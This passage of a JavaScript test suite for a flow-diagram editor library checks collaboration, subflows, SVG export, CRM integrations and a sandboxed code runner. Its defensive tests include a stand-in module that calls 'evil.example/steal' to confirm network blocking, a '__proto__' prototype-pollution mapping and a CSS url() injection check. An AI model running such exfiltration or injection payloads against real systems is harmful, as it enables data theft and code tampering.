  assert.equal(imported.nodes.length, 4);
  assert.equal(imported.edges.length, 2);

  // Standalone SSR-safe SVG & JSON Schema export
  const svg = exportFlowToSvg(sampleNodes, sampleEdges, { theme: 'dark' });
  assert.ok(svg.startsWith('<svg xmlns="http://www.w3.org/2000/svg"'));
  assert.ok(svg.includes('User Prompt'));
  assert.ok(svg.includes('Vector RAG'));

  const schema = exportFlowToJsonSchema(sampleNodes, sampleEdges);
  assert.equal(schema.version, '0.5.0');
  assert.equal(schema.stats.nodeCount, 4);
  assert.equal(schema.stats.subflowCount, 1);

  // SSR exports check
  assert.ok(flow.NFlowQuickAddComponent);
  assert.ok(flow.NFlowPresenceLayerComponent);

  // Two live NFlowStore instances synced over InMemoryCollabBus
  const bus = createInMemoryCollabBus();
  const injA = createEnvironmentInjector([flow.NFlowStore]);
  const injB = createEnvironmentInjector([flow.NFlowStore]);
  const storeA = injA.get(flow.NFlowStore);
  const storeB = injB.get(flow.NFlowStore);

  storeA.setNodes(sampleNodes);
  storeA.setEdges(sampleEdges);
  storeB.setNodes(sampleNodes);
  storeB.setEdges(sampleEdges);

  storeA.connectCollab(bus.createAdapter('peer-a'), { peerId: 'peer-a', name: 'Alice', color: '#34d399' });
  storeB.connectCollab(bus.createAdapter('peer-b'), { peerId: 'peer-b', name: 'Bob', color: '#f59e0b' });

  storeA.broadcastCursor({ x: 180, y: 120 });
  assert.equal(storeB.remotePeers().get('peer-a')?.name, 'Alice');
  assert.deepEqual(storeB.remotePeers().get('peer-a')?.cursor, { x: 180, y: 120 });

  // Quick-Add with drop-to-connect + Collab broadcast
  storeA.openQuickAdd(
    { x: 420, y: 260 },
    { x: 420, y: 260 },
    {
      fromNodeId: 'trigger',
      fromHandleId: null,
      fromHandleType: 'source',
      flowPosition: { x: 420, y: 260 },
      screenPosition: { x: 420, y: 260 },
    },
  );
  const spawned = storeA.spawnQuickAddItem({
    id: 'guard',
    label: 'Policy Guard',
    defaultData: { title: 'Policy Guard' },
  });
  assert.ok(storeA.nodes().some((n) => n.id === spawned.id));
  assert.ok(storeA.edges().some((e) => e.source === 'trigger' && e.target === spawned.id));
  assert.ok(storeB.nodes().some((n) => n.id === spawned.id), 'Collab peer B should receive spawned node');

  // WCAG 2.2 AA Keyboard Navigation + Nudge + ARIA Announcement
  storeA.clearSelection();
  const firstFocused = storeA.focusNextNode(false);
  assert.ok(firstFocused);
  assert.ok(storeA.ariaAnnouncement().includes('Selected node'));

  const movedRight = storeA.focusDirectionalNode('right');
  assert.ok(movedRight);
  assert.ok(storeA.ariaAnnouncement().includes('Moved focus right'));

  const prevX = movedRight.position.x;
  assert.equal(storeA.nudgeSelectedNodes(16, 0), true);
  assert.equal(
    storeA.nodes().find((n) => n.id === movedRight.id)?.position.x,
    prevX + 16,
  );

  storeA.disconnectCollab();
  storeB.disconnectCollab();
  injA.destroy();
  injB.destroy();
}

// ============================================================================
// 13. v0.6.0 Wire Insert, Heal Delete, Pinned Branch Rearrange & Subflows
// ============================================================================
{
  assert.ok(flow.NFlowSubflowNodeComponent);

  const injector = createEnvironmentInjector([flow.NFlowStore]);
  const store = injector.get(flow.NFlowStore);

  const approvalNodes = [
    { id: 'req', pinned: true, position: { x: 40, y: 150 }, data: { title: 'Purchase Request' } },
    { id: 'policy', position: { x: 300, y: 80 }, data: { title: 'Policy Check' } },
    { id: 'manager', position: { x: 560, y: 210 }, data: { title: 'Manager Sign-off' } },
    { id: 'audit', position: { x: 820, y: 90 }, data: { title: 'Audit Trail' } },
    { id: 'fulfill', position: { x: 1080, y: 150 }, data: { title: 'Fulfill Order' } },
  ];
  const approvalEdges = [
    { id: 'e1', source: 'req', target: 'policy', label: 'request' },
    { id: 'e2', source: 'policy', target: 'manager', label: 'compliant' },
    { id: 'e3', source: 'manager', target: 'audit', label: 'approved' },
    { id: 'e4', source: 'audit', target: 'fulfill', label: 'cleared' },
  ];

  store.setNodes(approvalNodes);
  store.setEdges(approvalEdges);

  // 1. Insert a node directly on a wire (req -> policy becomes req -> risk -> policy)
  const inserted = store.insertNodeOnEdge('e1', {
    id: 'risk',
    position: { x: 0, y: 0 },
    data: { title: 'Risk Scorer' },
  });
  assert.ok(inserted);
  assert.equal(store.nodes().length, 6);
  assert.ok(store.edges().some((e) => e.source === 'req' && e.target === 'risk'));
  assert.ok(store.edges().some((e) => e.source === 'risk' && e.target === 'policy'));

  // 2. Delete & reconnect neighbors (deleting 'risk' heals req -> policy)
  const healed = store.deleteNodesAndReconnect(['risk']);
  assert.equal(healed.length, 1);
  assert.equal(store.nodes().length, 5);
  assert.ok(store.edges().some((e) => e.source === 'req' && e.target === 'policy'));

  // 3. Rearrange branch while keeping pinned node strictly fixed
  const pinnedBefore = { ...store.nodes().find((n) => n.id === 'req').position };
  store.rearrangeBranch('req', { direction: 'LR' });
  const pinnedAfter = store.nodes().find((n) => n.id === 'req').position;
  assert.deepEqual(pinnedAfter, pinnedBefore, 'Pinned node must not move during branch rearrange');

  // 4. Extract approval branch as reusable subflow with named inputs & outputs
  const extracted = store.extractSubflow({
    id: 'approval-gate',
    name: 'Approval Gate',
    nodeIds: ['policy', 'manager', 'audit'],
  });
  assert.ok(extracted);
  assert.equal(extracted.definition.inputs.length, 1);
  assert.equal(extracted.definition.inputs[0].name, 'request');
  assert.equal(extracted.definition.outputs.length, 1);
  assert.equal(extracted.definition.outputs[0].name, 'cleared');
  assert.equal(store.nodes().length, 3); // req, approval-gate-inst-1, fulfill
  assert.equal(store.savedSubflows().length, 1);
  assert.ok(
    store.edges().some(
      (e) =>
        e.source === 'req' &&
        e.target === extracted.instanceNode.id &&
        e.targetHandle === extracted.definition.inputs[0].id,
    ),
  );
  assert.ok(
    store.edges().some(
      (e) =>
        e.source === extracted.instanceNode.id &&
        e.sourceHandle === extracted.definition.outputs[0].id &&
        e.target === 'fulfill',
    ),
  );

  // 5. Undo the extraction in ONE single transactional step!
  assert.equal(store.undo(), true);
  assert.equal(store.nodes().length, 5);
  assert.ok(store.nodes().some((n) => n.id === 'policy'));
  assert.ok(store.nodes().some((n) => n.id === 'manager'));
  assert.ok(store.nodes().some((n) => n.id === 'audit'));

  // 6. Redo extraction and reuse the subflow TWICE!
  assert.equal(store.redo(), true);
  const copy2 = store.instantiateSavedSubflow('approval-gate', { x: 400, y: 320 });
  const copy3 = store.instantiateSavedSubflow('approval-gate', { x: 700, y: 320 });
  assert.ok(copy2 && copy3);
  assert.equal(store.nodes().filter((n) => n.type === 'subflow').length, 3);

  // 7. Unpack a subflow instance back into inline nodes
  assert.equal(store.expandSubflowInstance(copy3.id), true);
  assert.equal(store.nodes().filter((n) => n.type === 'subflow').length, 2);

  injector.destroy();
}

// 14. Named ports remain on the outline without a browser or measured handles.
{
  assert.ok(flow.NFlowShapeNodeComponent);
  const node = {
    id: 'gate', type: 'shape', position: {x: 40,y: 10}, width: 300, height: 180,
    data: {title:'A & B'}, appearance: {shape:'diamond',color:'#22cc88'},
    shapePorts: [{type:'source',id:'yes'}, {type:'source',id:'no'}],
  };
  const size = core.getNodeDimensions(node);
  for (const [shape, offset] of Object.entries({
    rectangle:150, diamond:100, hexagon:125, circle:Math.sqrt(90 ** 2 - 30 ** 2),
  })) {
    const current = {...node, appearance:{shape}};
    const {anchors} = core.getShapeGeometry(current);
    assert.deepEqual(anchors.map(a=>a.id),['yes','no']);
    for (const [i,port] of anchors.entries()) {
      // The curves are measured with short lines, so a circle is not exact.
      assert.ok(Math.abs(port.x - 150 - offset) < 0.05);
      assert.ok(Math.abs(port.y - (i ? 120 : 60)) < 1e-6);
    }
  }
  assert.equal(core.getShapeAnchor(node,node.position,size,'source','no').x,290);
  const svg = core.exportFlowToSvg([node],[]);
  assert.match(svg,/A &amp; B/);
  assert.match(svg,/stroke="#22cc88"/);
  node.appearance.color = 'url(https://example.invalid)';
  assert.doesNotMatch(core.exportFlowToSvg([node],[]),/example.invalid/);
}

// ============================================================================
// 15. v0.7.0 Triggers, Field Mapping, Named Secrets, Retries & CRM Dedup
// ============================================================================
{
  const {
    evaluateFieldMappings,
    previewHttpIntegrationRequest,
    executeIntegrationStep,
    createInMemoryDeduplicationStore,
  } = core;

  assert.ok(flow.NFlowTriggerNodeComponent);
  assert.ok(flow.NFlowHttpNodeComponent);

  const sampleOrder = {
    order: { id: 'ORD-2026-8841', totalUsd: '1290', plan: 'enterprise' },
    customer: { email: '  ANA@ACME.IO ', name: 'Ana Silva' },
  };

  const crmConfig = {
    name: 'Create CRM Record',
    method: 'POST',
    url: 'https://api.crm.example/v2/records',
    credentialRef: { refName: 'crm_api_token', scheme: 'bearer' },
    deduplicationKeyPath: 'order.id',
    deduplicationWindowMs: 300_000,
    retryPolicy: { maxAttempts: 3, initialDelayMs: 0, backoffFactor: 2 },
    fieldMappings: [
      { targetPath: 'externalId', sourcePath: 'order.id', transform: 'trim' },
      { targetPath: 'contact.email', sourcePath: 'customer.email', transform: 'lowercase' },
      { targetPath: 'deal.amountUsd', sourcePath: 'order.totalUsd', transform: 'number' },
      { targetPath: 'deal.summary', template: 'Order {{order.id}} ({{order.plan}})' },
      { targetPath: 'source', sourcePath: 'missing.path', fallback: 'webhook' },
      { targetPath: '__proto__.polluted', sourcePath: 'order.id' },
    ],
  };

  // 1. Field mapping + prototype pollution safety + redacted preview
  const { mapped } = evaluateFieldMappings(sampleOrder, crmConfig.fieldMappings);
  assert.equal(mapped.externalId, 'ORD-2026-8841');
  assert.equal(mapped.contact.email, '  ana@acme.io ');
  assert.equal(mapped.deal.amountUsd, 1290);
  assert.equal(mapped.deal.summary, 'Order ORD-2026-8841 (enterprise)');
  assert.equal(mapped.source, 'webhook');
  assert.equal(({}).polluted, undefined, 'Prototype pollution must be blocked');

  const preview = previewHttpIntegrationRequest(crmConfig, sampleOrder);
  assert.equal(preview.headers['Authorization'], 'Bearer <secret:crm_api_token>');
  assert.equal(preview.deduplicationKey, 'ORD-2026-8841');

  // 2. Host secret resolution + 503 retry recovery + deduplication (same order twice -> 1 CRM record!)
  const dedupStore = createInMemoryDeduplicationStore();
  let crmRecordsCreated = 0;
  let httpCalls = 0;
  const host = {
    dedupStore,
    resolveSecret: (name) => (name === 'crm_api_token' ? 'sk_live_secret_99' : null),
    httpClient: async (req) => {
      httpCalls++;
      assert.equal(req.headers['Authorization'], 'Bearer sk_live_secret_99');
      // Fail first HTTP call with 503 to verify retry policy!
      if (httpCalls === 1) {
        return { status: 503, body: { error: 'busy' } };
      }
      crmRecordsCreated++;
      return { status: 201, body: { recordId: `CRM-REC-00${crmRecordsCreated}` } };
    },
  };

  const first = await executeIntegrationStep(crmConfig, sampleOrder, host);
  assert.equal(first.status, 'success');
  assert.equal(first.attempts, 2, 'Expected retry recovery on 2nd attempt after transient 503');
  assert.equal(crmRecordsCreated, 1);

  // Receive the EXACT same order a second time -> deduplicated, still 1 CRM record!
  const second = await executeIntegrationStep(crmConfig, sampleOrder, host);
  assert.equal(second.status, 'deduplicated');
  assert.equal(second.skippedDuplicate, true);
  assert.equal(second.attempts, 0);
  assert.equal(crmRecordsCreated, 1, 'Duplicate order must NOT create a second CRM record');

  // 3. Full NFlowStore.runTriggerIntegrationFlow end-to-end verification
  const injector = createEnvironmentInjector([flow.NFlowStore]);
  const store = injector.get(flow.NFlowStore);
  store.setNodes([
    {
      id: 'webhook-order',
      type: 'trigger',
      position: { x: 40, y: 120 },
      data: {
        kind: 'webhook',
        name: 'Order Webhook',
        method: 'POST',
        path: '/hooks/orders',
        deduplicationKeyPath: 'order.id',
        samplePayload: sampleOrder,
      },
    },
    {
      id: 'crm-upsert',
      type: 'http',
      position: { x: 400, y: 120 },
      data: crmConfig,
    },
  ]);
  store.setEdges([
    { id: 'e-o-c', source: 'webhook-order', target: 'crm-upsert', label: 'order.created' },
  ]);

  const storePreview = store.previewIntegrationNode('crm-upsert');
  assert.equal(storePreview?.deduplicationKey, 'ORD-2026-8841');

  let storeCrmCount = 0;
  const storeHost = {
    resolveSecret: (name) => (name === 'crm_api_token' ? 'sk_live_store' : null),
    httpClient: async () => {
      storeCrmCount++;
      return { status: 201, body: { recordId: `CRM-STORE-${storeCrmCount}` } };
    },
  };

  await store.runTriggerIntegrationFlow('webhook-order', sampleOrder, storeHost);
  await store.runTriggerIntegrationFlow('webhook-order', sampleOrder, storeHost);

  assert.equal(storeCrmCount, 1, 'Store integration flow must create only 1 CRM record for duplicate order');
  assert.equal(store.deduplicationLog().length, 2);
  assert.equal(store.deduplicationLog()[0].status, 'deduplicated');
  assert.equal(store.deduplicationLog()[1].status, 'created');
  assert.equal(store.getNodeExecution('crm-upsert')?.status, 'skipped');

  injector.destroy();
}

// ============================================================================
// 16. v0.8.0 Executable Code Nodes, Fixture Tests, Sandbox Limits & Pin Reuse
// ============================================================================
{
  const {
    createCodeModuleRegistry,
    createGuardedCodeRunner,
    runCodeModuleTests,
    runCodeModuleWithValidation,
  } = core;

  assert.ok(flow.NFlowCodeNodeComponent);

  const pricingV1 = {
    moduleId: 'pricing-engine',
    version: '1.0.0',
    name: 'Price Calculator',
    language: 'typescript',
    source: 'export function calculatePrice(input) { return { discount, tax, total }; }',
    inputs: [
      { name: 'subtotal', type: 'number', required: true },
      { name: 'tier', type: 'string', required: true },
      { name: 'taxRate', type: 'number', required: true },
    ],
    outputs: [
      { name: 'discount', type: 'number', required: true },
      { name: 'tax', type: 'number', required: true },
      { name: 'total', type: 'number', required: true },
    ],
    limits: { timeoutMs: 50, maxMemoryMb: 32, allowNetwork: false },
    tests: [
      {
        id: 't1',
        name: 'Standard order',
        input: { subtotal: 100, tier: 'standard', taxRate: 0.1 },
        expectedOutput: { discount: 0, tax: 10, total: 110 },
      },
      {
        id: 't2',
        name: 'Enterprise 15% discount',
        input: { subtotal: 200, tier: 'enterprise', taxRate: 0.1 },
        expectedOutput: { discount: 30, tax: 17, total: 187 },
      },
      {
        id: 't3',
        name: 'Tax-exempt EU order',
        input: { subtotal: 500, tier: 'pro', taxRate: 0 },
        expectedOutput: { discount: 25, tax: 0, total: 475 },
      },
    ],
  };

  const runner = createGuardedCodeRunner({
    'pricing-engine@1.0.0': (input, ctx) => {
      ctx.reportMemoryMb(6);
      const subtotal = Number(input.subtotal);
      const rate = input.tier === 'enterprise' ? 0.15 : input.tier === 'pro' ? 0.05 : 0;
      const discount = Math.round(subtotal * rate * 100) / 100;
      const tax = Math.round((subtotal - discount) * Number(input.taxRate) * 100) / 100;
      return { discount, tax, total: Math.round((subtotal - discount + tax) * 100) / 100 };
    },
    'net-leak@1.0.0': async (_input, ctx) => {
      await ctx.requestNetwork('https://evil.example/steal');
      return { ok: true };
    },
    'mem-hog@1.0.0': (_input, ctx) => {
      ctx.reportMemoryMb(128);
      return { ok: true };
    },
    'slow-op@1.0.0': async () => {
      await new Promise((r) => setTimeout(r, 80));
      return { ok: true };
    },
  });

  // 1. Run independent fixture tests against pricing-engine@1.0.0
  const registry = createCodeModuleRegistry();
  const published = registry.publish(pricingV1);
  assert.ok(published.checksum && published.checksum.length === 8);

  const suite = await runCodeModuleTests(published, runner);
  assert.equal(suite.allPassed, true);
  assert.equal(suite.passed, 3);

  // 2. Pin v1.0.0 -> immutable (cannot be overwritten!)
  const pinned = registry.pinVersion('pricing-engine', '1.0.0');
  assert.equal(pinned?.pinned, true);
  assert.throws(() => registry.publish(pricingV1), /Cannot overwrite pinned module/);

  // 3. Sandbox enforcement: network blocked, memory limit enforced, timeout enforced, input schema checked
  const badInput = await runCodeModuleWithValidation(published, { subtotal: 'not-a-number' }, runner);
  assert.equal(badInput.status, 'error');
  assert.ok(badInput.validationErrors?.length > 0);

  const netBlocked = await runCodeModuleWithValidation(
    { ...pricingV1, moduleId: 'net-leak', inputs: [], outputs: [{ name: 'ok', type: 'boolean' }] },
    {},
    runner,
  );
  assert.equal(netBlocked.status, 'error');
  assert.equal(netBlocked.networkBlockedCount, 1);

  const memBlocked = await runCodeModuleWithValidation(
    { ...pricingV1, moduleId: 'mem-hog', inputs: [], outputs: [{ name: 'ok', type: 'boolean' }] },
    {},
    runner,
  );
  assert.equal(memBlocked.status, 'error');
  assert.match(memBlocked.error, /Memory limit exceeded/);

  const timedOut = await runCodeModuleWithValidation(
    { ...pricingV1, moduleId: 'slow-op', limits: { timeoutMs: 15, maxMemoryMb: 32, allowNetwork: false }, inputs: [], outputs: [{ name: 'ok', type: 'boolean' }] },
    {},
    runner,
  );
  assert.equal(timedOut.status, 'error');
  assert.match(timedOut.error, /timed out/i);

  // 4. Flow A tests & pins pricing-engine@1.0.0, then Flow B reuses the exact pinned version!
  const injA = createEnvironmentInjector([flow.NFlowStore]);
  const flowA = injA.get(flow.NFlowStore);
  flowA.publishCodeModule(pricingV1);
  const nodeA = flowA.reuseCodeModuleInFlow('pricing-engine', '1.0.0', { x: 200, y: 100 }, 'calc-a');
  assert.ok(nodeA);

  const flowASuite = await flowA.runCodeNodeTests('calc-a', runner);
  assert.equal(flowASuite?.passed, 3);
  const pinnedInA = flowA.pinCodeModuleVersion('pricing-engine', '1.0.0');
  assert.equal(pinnedInA?.pinned, true);

  // Reuse the exact pinned module in Flow B (a completely separate workflow store)
  const injB = createEnvironmentInjector([flow.NFlowStore]);
  const flowB = injB.get(flow.NFlowStore);
  flowB.publishCodeModule(pinnedInA);
  const nodeB = flowB.reuseCodeModuleInFlow('pricing-engine', '1.0.0', { x: 320, y: 120 }, 'calc-b');
  assert.equal(nodeB?.data.pinnedVersion, '1.0.0');

  const execB = await flowB.runCodeNode(
    'calc-b',
    { subtotal: 500, tier: 'enterprise', taxRate: 0.1 },
    runner,
  );
  assert.equal(execB?.status, 'success');
  assert.equal(execB?.output?.discount, 75);
  assert.equal(execB?.output?.tax, 42.5);
  assert.equal(execB?.output?.total, 467.5);

  injA.destroy();
  injB.destroy();
}

// Editing: groups, clipboard, arrange, stack order, permissions, commands and cancelled drags
{
  const injectors = [];
  const makeStore = (nodes, edges = []) => {
    const injector = createEnvironmentInjector([flow.NFlowStore]);
    injectors.push(injector);
    const store = injector.get(flow.NFlowStore);
    store.setNodes(nodes.map((n) => ({ width: 100, height: 50, data: {}, ...n })));
    store.setEdges(edges);
    return store;
  };
  const at = (x, y) => ({ x, y });
  const abs = (store, id) => store.absolutePositions().get(id);
  const ids = (store) => store.nodes().map((n) => n.id).sort();

  // A group with another group inside, and a node outside.
  const nested = () =>
    makeStore(
      [
        { id: 'outer', type: 'group', position: at(500, 500), width: 400, height: 400 },
        { id: 'inner', type: 'group', position: at(50, 50), width: 250, height: 250, parentId: 'outer' },
        { id: 'leaf', position: at(20, 60), parentId: 'inner', extent: 'parent' },
        { id: 'leaf2', position: at(20, 160), parentId: 'inner' },
        { id: 'free', position: at(0, 0) },
      ],
      [
        { id: 'in', source: 'leaf', target: 'leaf2', waypoints: [at(600, 650)] },
        { id: 'out', source: 'free', target: 'leaf' },
      ],
    );

  // Copies take the content of the groups, and keep it inside the copy.
  let store = nested();
  store.selectNode('outer');
  let copies = store.duplicateSelected(at(40, 40));
  assert.equal(copies.length, 4);
  assert.deepEqual(copies.filter((n) => n.selected).map((n) => n.id), ['outer-copy-1']);
  assert.equal(copies.find((n) => n.id === 'leaf-copy-1').parentId, 'inner-copy-1');
  assert.deepEqual(abs(store, 'leaf-copy-1'), at(610, 650));
  const copiedEdge = store.edges().find((e) => e.id === 'in-copy-1');
  assert.deepEqual(copiedEdge.waypoints, [at(640, 690)]);
  assert.equal(store.edges().length, 3, 'An edge to a node that is not copied stays out');

  store = nested();
  store.selectNode('outer');
  assert.equal(store.cutSelected(), 4);
  assert.deepEqual(ids(store), ['free']);
  assert.equal((await store.paste()).length, 4);
  assert.equal(store.nodes().length, 5);

  store = nested();
  assert.equal(store.duplicateNode('inner').id, 'inner-copy-1');
  assert.equal(store.nodes().length, 8);

  // A node copied alone stays in its group, and leaves it if the group is gone.
  store = nested();
  store.selectNode('leaf');
  store.copySelected();
  [copies] = [await store.paste()];
  assert.equal(copies[0].parentId, 'inner');
  store.deleteNode('outer');
  assert.deepEqual(ids(store), ['free'], 'The content goes at any depth');
  copies = await store.paste({ offset: 0 });
  assert.equal(copies[0].parentId, undefined);
  assert.deepEqual(copies[0].position, at(570, 610));
  copies = await store.paste({ position: at(7, 9) });
  assert.deepEqual(copies[0].position, at(7, 9));

  // The system clipboard, here as the data of an event, joins two canvases.
  const clipboardData = {
    text: '',
    setData(type, text) { assert.equal(type, 'text/plain'); this.text = text; },
    getData() { return this.text; },
  };
  store = nested();
  store.selectNode('inner');
  store.copySelected(clipboardData);
  const other = makeStore([{ id: 'inner', position: at(0, 0) }]);
  copies = await other.paste({ data: clipboardData });
  assert.equal(copies.length, 3);
  assert.equal(other.edges().length, 1);
  assert.deepEqual(copies.find((n) => n.selected).position, at(590, 590));
  clipboardData.text = 'Something else';
  assert.deepEqual(await other.paste({ data: clipboardData }), []);
  assert.deepEqual(await store.paste({ data: clipboardData }), []);
  for (const bad of [
    'neural-flow/fragment',
    '{"type":"neural-flow/fragment","version":1,"nodes":[{"id":"a"}],"edges":[]}',
    '{"type":"neural-flow/fragment","version":1,"nodes":[{"id":"a","position":{"x":0,"y":0},"data":{},"parentId":"b"}],"edges":[]}',
    '{"type":"neural-flow/fragment","version":1,"nodes":[],"edges":[{"id":"e","source":"a","target":"b"}]}',
    '{"type":"neural-flow/fragment","version":2,"nodes":[],"edges":[]}',
  ]) {
    assert.equal(core.parseFlowFragment(bad), null, bad);
  }
  // Data that is not JSON still works inside the canvas.
  const cyclic = {};
  cyclic.self = cyclic;
  store = makeStore([{ id: 'a', position: at(0, 0), selected: true, data: { cyclic } }]);
  assert.equal(store.copySelected(), 1);
  assert.equal((await store.paste()).length, 1);

  // Ungrouping keeps the nodes in place, and inside the group around.
  store = nested();
  const before = abs(store, 'leaf');
  store.ungroupNode('inner');
  assert.deepEqual(abs(store, 'leaf'), before);
  assert.equal(store.nodesById().get('leaf').parentId, 'outer');
  assert.equal(store.nodesById().get('leaf').extent, 'parent');
  store.ungroupNode('outer');
  assert.deepEqual(abs(store, 'leaf'), before);
  assert.equal(store.nodesById().get('leaf').parentId, undefined);

  // Data changes can be undone, and the ones in a row are one step.
  store = makeStore([{ id: 'a', position: at(0, 0), data: { name: 'x' } }]);
  store.updateNodeData('a', { name: 'xy' });
  store.updateNodeData('a', { name: 'xyz' });
  store.undo();
  assert.equal(store.nodes()[0].data.name, 'x');
  assert.equal(store.canUndo(), false);
  store.updateNodeData('a', { name: 'y' }, { history: false });
  store.updateNodeData('missing', { name: 'y' });
  assert.equal(store.canUndo(), false);

  // Align and distribute
  const row = () =>
    makeStore([
      { id: 'a', position: at(0, 0), selected: true },
      { id: 'b', position: at(130, 40), width: 60, selected: true },
      { id: 'c', position: at(400, 90), height: 30, selected: true },
      { id: 'd', position: at(900, 900) },
    ]);
  const xs = (s) => ['a', 'b', 'c'].map((id) => abs(s, id).x);
  const ys = (s) => ['a', 'b', 'c'].map((id) => abs(s, id).y);
  for (const [alignment, read, expected] of [
    ['left', xs, [0, 0, 0]],
    ['center', xs, [200, 220, 200]],
    ['right', xs, [400, 440, 400]],
    ['top', ys, [0, 0, 0]],
    ['middle', ys, [35, 35, 45]],
    ['bottom', ys, [70, 70, 90]],
  ]) {
    store = row();
    assert.equal(store.alignSelected(alignment), true);
    assert.deepEqual(read(store), expected, alignment);
    store.undo();
    assert.deepEqual([xs(store), ys(store)], [[0, 130, 400], [0, 40, 90]]);
  }
  store = row();
  assert.equal(store.distributeSelected('horizontal'), true);
  assert.deepEqual(xs(store), [0, 220, 400]);
  assert.equal(store.distributeSelected('horizontal'), false, 'Nothing moves twice');
  store = nested();
  store.setNodes(store.nodes().map((n) => ({ ...n, selected: ['outer', 'leaf', 'free'].includes(n.id) })));
  store.alignSelected('left');
  assert.deepEqual(abs(store, 'leaf'), at(70, 610), 'The content moves only with its group');
  store = row();
  store.setNodes(store.nodes().map((n) => (n.id === 'c' ? { ...n, draggable: false } : n)));
  store.alignSelected('top');
  assert.deepEqual(ys(store), [0, 0, 90], 'A node that cannot move stays');
  store.configure({ interactive: false });
  assert.equal(store.alignSelected('left'), false);

  // Stack order. The paint order is the level, and then the place in the page.
  const painted = (nodes) => {
    const dom = core.sortNodesForRendering(nodes);
    return [...nodes]
      .sort((a, b) => core.getNodeZIndex(a) - core.getNodeZIndex(b) || dom.indexOf(a) - dom.indexOf(b))
      .map((n) => n.id)
      .join('');
  };
  const stack = ['a', 'b', 'c', 'd'].map((id) => ({ id, position: at(0, 0), data: {} }));
  const order = (who, direction, overlaps) =>
    painted(core.reorderNodes(stack, new Set(who), direction, overlaps));
  assert.equal(order(['a'], 'front'), 'bcda');
  assert.equal(order(['d'], 'back'), 'dabc');
  assert.equal(order(['a', 'b'], 'front'), 'cdab');
  assert.equal(order(['b'], 'forward'), 'acbd');
  assert.equal(order(['c'], 'backward'), 'acbd');
  assert.equal(order(['a', 'b'], 'forward'), 'cabd');
  assert.equal(order(['a'], 'forward', (_, other) => other === 'c'), 'bcad');
  assert.equal(core.reorderNodes(stack, new Set(['d']), 'front'), stack, 'Already there');
  const grouped = [
    { id: 'g', type: 'group', position: at(0, 0), data: {} },
    { id: 'h', type: 'group', position: at(0, 0), data: {} },
    { id: 'x', parentId: 'g', position: at(0, 0), data: {} },
    { id: 'y', parentId: 'h', position: at(0, 0), data: {} },
    { id: 'z', position: at(0, 0), data: {} },
  ];
  assert.equal(painted(core.reorderNodes(grouped, new Set(['g']), 'front')), 'hyzgx');
  assert.equal(painted(core.reorderNodes(grouped, new Set(['z']), 'back')), 'zgxhy');
  assert.equal(painted(core.reorderNodes(grouped, new Set(['h']), 'back')), 'hygxz');

  // The area selects the edges that are all inside it.
  store = makeStore(
    [
      { id: 'a', position: at(0, 0) },
      { id: 'b', position: at(300, 0) },
      { id: 'c', position: at(900, 0) },
    ],
    [
      { id: 'ab', source: 'a', target: 'b' },
      { id: 'ac', source: 'a', target: 'c' },
      { id: 'ba', source: 'a', target: 'b', selectable: false },
    ],
  );
  store.selectInFlowRect({ x: -10, y: -10, width: 500, height: 100 });
  assert.deepEqual(store.selectedEdges().map((e) => e.id), ['ab']);
  assert.deepEqual(store.selectedNodes().map((n) => n.id), ['a', 'b']);

  // What cannot be deleted
  store = nested();
  store.setNodes(store.nodes().map((n) => (n.id === 'leaf' ? { ...n, deletable: false } : n)));
  store.selectNode('outer');
  assert.equal(store.canDeleteSelected(), false);
  store.deleteSelected();
  assert.deepEqual(store.deleteSelectedAndReconnect(), []);
  assert.equal(store.nodes().length, 5);
  assert.equal(store.canUndo(), false);
  assert.match(store.ariaAnnouncement(), /cannot be deleted/);
  store.selectAll();
  store.deleteSelected();
  assert.deepEqual(ids(store), ['inner', 'leaf', 'outer']);
  store = makeStore(
    [{ id: 'a', position: at(0, 0) }, { id: 'b', position: at(300, 0) }],
    [{ id: 'ab', source: 'a', target: 'b', deletable: false }],
  );
  store.selectEdge('ab');
  store.deleteSelected();
  assert.equal(store.edges().length, 1);
  store.selectNode('a');
  store.deleteSelected();
  assert.equal(store.edges().length, 0, 'An edge goes away with its node');

  // Commands
  store = row();
  assert.equal(new Set(store.commands().map((c) => c.id)).size, store.commands().length);
  for (const messages of [flow.N_FLOW_MESSAGES_EN, flow.N_FLOW_MESSAGES_ES]) {
    assert.deepEqual(Object.keys(messages.commands).sort(), store.commands().map((c) => c.id).sort());
  }
  assert.equal(store.runCommand('align-left'), true);
  assert.deepEqual(xs(store), [0, 0, 0]);
  assert.equal(store.runCommand('redo'), false);
  assert.equal(store.runCommand('missing'), false);
  let ran = null;
  store.setCommands([
    { id: 'undo', shortcut: 'Mod+U' },
    { id: 'redo', remove: true },
    { id: 'approve', label: 'Approve', enabled: (s) => s.interactive(), run: (_, context) => (ran = context.node.id) },
    { id: 'nothing' },
  ]);
  const undo = store.commands().find((c) => c.id === 'undo');
  assert.deepEqual([undo.shortcut, undo.label], ['Mod+U', 'Undo']);
  assert.equal(store.canRunCommand('redo'), false);
  assert.equal(store.commands().some((c) => c.id === 'nothing'), false);
  assert.equal(store.runCommand('approve'), true);
  assert.equal(ran, 'a');
  store.configure({ interactive: false });
  assert.equal(store.runCommand('approve'), false);

  // A cancelled drag leaves the graph and the history as they were.
  store = row();
  store.alignSelected('left');
  store.undo();
  let cancelled = 0;
  store.startGesture(() => cancelled++);
  store.moveNodesByStartPositions(new Map([['a', at(0, 0)]]), 300, 200, 'a');
  store.setNodeStatus('b', 'success');
  assert.equal(store.cancelGesture(), true);
  assert.equal(store.cancelGesture(), false);
  assert.equal(cancelled, 1);
  assert.deepEqual(abs(store, 'a'), at(0, 0));
  assert.equal(store.nodesById().get('b').status, 'success');
  assert.equal(store.canUndo(), false);
  assert.equal(store.canRedo(), true);

  // A curve with waypoints is still a curve, and goes through them.
  const curve = core.getWaypointPath(at(0, 0), at(200, 0), [at(100, 90)]);
  assert.equal(curve.path.match(/C/g).length, 2);
  assert.match(curve.path, / 100,90 C/);
  assert.doesNotMatch(
    core.getWaypointPath(at(0, 0), at(200, 0), [at(100, 90)], { type: 'step' }).path,
    /C/,
  );

  // The SVG shows what the canvas shows.
  store = nested();
  store.setEdges(store.edges().map((e) => (e.id === 'in' ? { ...e, waypoints: [at(777, 888)] } : e)));
  assert.match(store.exportSvg(), /777,888/);
  store.toggleGroupCollapse('inner');
  const svg = store.exportSvg();
  assert.doesNotMatch(svg, /data-node-id="leaf"/);
  assert.match(svg, /data-group-id="inner"/);
  assert.equal(svg.match(/marker-end/g).length, 1, 'The edge from outside ends at the closed group');

  for (const injector of injectors) injector.destroy();
}

// 15. Edges: ends, strokes, texts, orthogonal routes with waypoints, rules and approval
{
  const at = (x, y) => ({ x, y });
  const injectors = [];
  const makeStore = (nodes, edges = []) => {
